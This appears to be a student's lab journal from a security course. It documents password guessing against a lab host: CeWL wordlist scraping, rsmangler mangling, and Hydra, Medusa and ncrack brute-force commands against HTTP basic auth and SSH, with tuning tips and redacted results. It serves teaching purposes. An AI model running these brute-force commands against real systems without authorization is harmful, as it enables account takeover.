# Lab 5.1 - Password Guessing and Cracking

## Overview
This journal documents techniques and tools used for password guessing attacks against web authentication and SSH services in a controlled lab environment.

**Target:** 10.0.5.21  
**Date:** September 29, 2025

---

## CEWL - Custom Wordlist Generator

### Purpose
CEWL (Custom Word List generator) crawls websites to create targeted wordlists based on content found on specific pages.

### Commands Used

```bash
# Basic syntax
cewl http://10.0.5.21/bios/frodo.html -d 2 -m 5 -w frodo_raw.txt
cewl http://10.0.5.21/bios/pippin.html -d 2 -m 5 -w pippin_raw.txt
cewl http://10.0.5.21/bios/bilbo.html -d 2 -m 5 -w bilbo_raw.txt
cewl http://10.0.5.21/bios/samwise.html -d 2 -m 5 -w samwise_raw.txt
```

### Key Parameters
- `-d <depth>` - Crawl depth (how many links deep to follow)
- `-m <length>` - Minimum word length to capture
- `-w <file>` - Output file for wordlist
- `--with-numbers` - Include words with numbers (optional)

### Best Practices
- Focus on **proper nouns** from biographical pages
- Use full page URLs, not shortened versions
- Target depth of 1-2 to avoid gathering too much irrelevant content
- Minimum word length of 5+ characters helps filter common words

### Post-Processing
After generating raw wordlists:
1. Review and manually edit files
2. Remove common words (the, and, is, from, etc.)
3. Keep 4-5 most unique/interesting proper nouns per target
4. Focus on names, places, and significant terms from bios

---

## rsmangler - Wordlist Mangling

### Purpose
rsmangler takes wordlists and creates variations by adding numbers, special characters, mixed case, leet speak, and other common password patterns.

### Commands Used

```bash
rsmangler --file frodo_raw.txt --output frodo_mangled.txt --min 9 --max 12
rsmangler --file pippin_raw.txt --output pippin_mangled.txt --min 9 --max 12
rsmangler --file bilbo_raw.txt --output bilbo_mangled.txt --min 9 --max 12
rsmangler --file samwise_raw.txt --output samwise_mangled.txt --min 9 --max 12
```

### Key Parameters
- `--file <input>` - Source wordlist
- `--output <output>` - Mangled output file
- `--min <num>` - Minimum password length
- `--max <num>` - Maximum password length
- Various disable switches available (check man page)

### Configuration
- Password length: 9-12 characters (lab requirement)
- Target wordlist size: Under 1,500 entries for efficiency
- Check size with: `wc -l mangled.txt`

### Important Notes
⚠️ **CRITICAL:** Source wordlist file MUST have a newline at the end
- Open file in nano and verify blank line after last word
- rsmangler may fail or produce incomplete output without this

### Mangling Techniques Applied
- Capitalization variations (First, CAPS, MiXeD)
- Leet speak substitutions (a=4, e=3, i=1, o=0, s=5, t=7)
- Appending years (2024, 2025, etc.)
- Adding special characters (!@#$%^&*)
- Number prefixes and suffixes

---

## Password Cracking Tools

### Hydra (Primary Tool Used)

#### HTTP Basic Authentication

```bash
# Basic syntax
hydra -l <username> -P <password_file> <target> http-get /<directory>/

# Example commands
hydra -l frodo -P frodo_mangled.txt 10.0.5.21 http-get /secret/
hydra -l bilbo -P bilbo_mangled.txt 10.0.5.21 http-get /secret/
hydra -l samwise -P samwise_mangled.txt 10.0.5.21 http-get /secret/
hydra -l pippin -P pippin_mangled.txt 10.0.5.21 http-get /secret/
```

**⚠️ CRITICAL ISSUE:** Hydra produces false positives if you omit the trailing `/` on protected directories!
- ❌ Wrong: `http-get /secret`
- ✅ Correct: `http-get /secret/`

**Always validate successful credentials in a browser!**

#### SSH Authentication

```bash
# Basic syntax
hydra -l <username> -P <password_file> ssh://<target>

# Example commands
hydra -l frodo.baggins -P frodo_mangled.txt ssh://10.0.5.21 -t 4
hydra -l bilbo.baggins -P bilbo_mangled.txt ssh://10.0.5.21 -t 4
hydra -l samwise.gamgee -P samwise_mangled.txt ssh://10.0.5.21 -t 4
```

**Note:** SSH usernames use `first.lastname` format, NOT just first names

#### Useful Hydra Flags
- `-l <user>` - Single username
- `-L <file>` - Username list
- `-p <pass>` - Single password
- `-P <file>` - Password list
- `-t <num>` - Number of parallel tasks (default 16)
- `-v` - Verbose mode
- `-V` - Show login attempts
- `-f` - Exit after first valid credential found

#### SSH-Specific Considerations
- SSH is MUCH slower than HTTP authentication
- SSH servers often limit parallel connections
- Use `-t 4` to limit parallel tasks and avoid connection issues
- Expect ~150 tries/minute vs thousands for HTTP
- SSH may tear down sessions after failed attempts

### Alternative Tools (Not Used in This Lab)

#### Medusa
```bash
# Syntax
medusa -h <host> -u <user> -P <passfile> -M <module>

# Example
medusa -h 10.0.5.21 -u frodo -P frodo_mangled.txt -M http
medusa -h 10.0.5.21 -u frodo.baggins -P frodo_mangled.txt -M ssh
```

#### ncrack
```bash
# Syntax
ncrack -u <user> -P <passfile> <host>:<port>

# Example
ncrack -u frodo -P frodo_mangled.txt 10.0.5.21:80
ncrack -u frodo.baggins -P frodo_mangled.txt 10.0.5.21:22
```

---

## Issues Encountered and Resolutions

### Issue 1: DNS Lookup Failures
**Problem:** Initial nslookup commands returned "Non-existent domain"

**Cause:** Not querying the correct DNS server (shire DNS)

**Resolution:** 
```bash
# Specify shire DNS server explicitly
nslookup 10.0.5.21 10.0.5.1
# or
nslookup 10.0.5.21 10.0.5.2
```

### Issue 2: Hydra False Positives (HTTP)
**Problem:** Hydra reported successful password but browser authentication failed

**Cause:** Missing trailing `/` on protected directory path

**Resolution:**
- Always include trailing slash: `http-get /secret/`
- Validate ALL successful credentials manually in browser
- Test URL format: `http://username:password@10.0.5.21/secret/`

### Issue 3: SSH Connection Limits
**Problem:** Hydra SSH attacks getting connection refused or very slow

**Cause:** Too many parallel connections overwhelming SSH service

**Resolution:**
```bash
# Limit parallel tasks to 4
hydra -l user.name -P wordlist.txt ssh://10.0.5.21 -t 4
```

### Issue 4: rsmangler Not Working
**Problem:** rsmangler producing errors or incomplete output

**Cause:** Source wordlist missing newline at end of file

**Resolution:**
- Open file in nano
- Ensure blank line exists after last word
- Save and re-run rsmangler

### Issue 5: Wordlist Too Large
**Problem:** Password cracking taking extremely long

**Cause:** Mangled wordlists exceeding 1,500 entries

**Resolution:**
- Start with only 4-5 best words from CEWL output
- Manually curate source lists before mangling
- Check size: `wc -l wordlist.txt`
- Remove unlikely candidates

---

## Discovered Credentials

### HTTP Authentication (username format: firstname)

| Username | Password | Status |
|----------|----------|--------|
| frodo    | [REDACTED] | ✓ Verified |
| bilbo    | [REDACTED] | ✓ Verified |
| samwise  | [REDACTED] | ✓ Verified |
| pippin   | [REDACTED] | ✓ Verified |

### SSH Authentication (username format: first.lastname)

| Username        | Password | Status |
|-----------------|----------|--------|
| frodo.baggins   | [REDACTED] | ✓ Verified |
| bilbo.baggins   | [REDACTED] | ✓ Verified |
| samwise.gamgee  | [REDACTED] | ✓ Verified |

**Note:** Pippin SSH account not tested (nickname, not proper first name)

---

## Key Takeaways

### What Worked Well
1. **Targeted wordlists** - CEWL scraped biographical content produced highly relevant password candidates
2. **Proper noun focus** - Names, places, and significant terms from bios were most successful
3. **Systematic approach** - One target at a time, verify each success before moving on
4. **Tool selection** - Hydra provided good balance of speed and reliability

### Lessons Learned
1. **Always validate** - Don't trust tool output alone, manually verify all credentials
2. **Read the warnings** - Hydra's false positive warning about trailing `/` is critical
3. **Patience with SSH** - SSH brute forcing is inherently slower, adjust expectations
4. **Quality over quantity** - Smaller, well-curated wordlists outperform large generic ones
5. **Documentation matters** - These credentials will be needed later in the course

---
## Reflection
1. My passwords are not guessable, surely someone could sit behind their computer and spam passwords but it would take a while if not forever, for them to actually guess mine.
2. I can improve my password tradecraft by creating different passwords with unique characters and numbers. Additionally, capitalizing random points in the password can help protect against certain attacks.
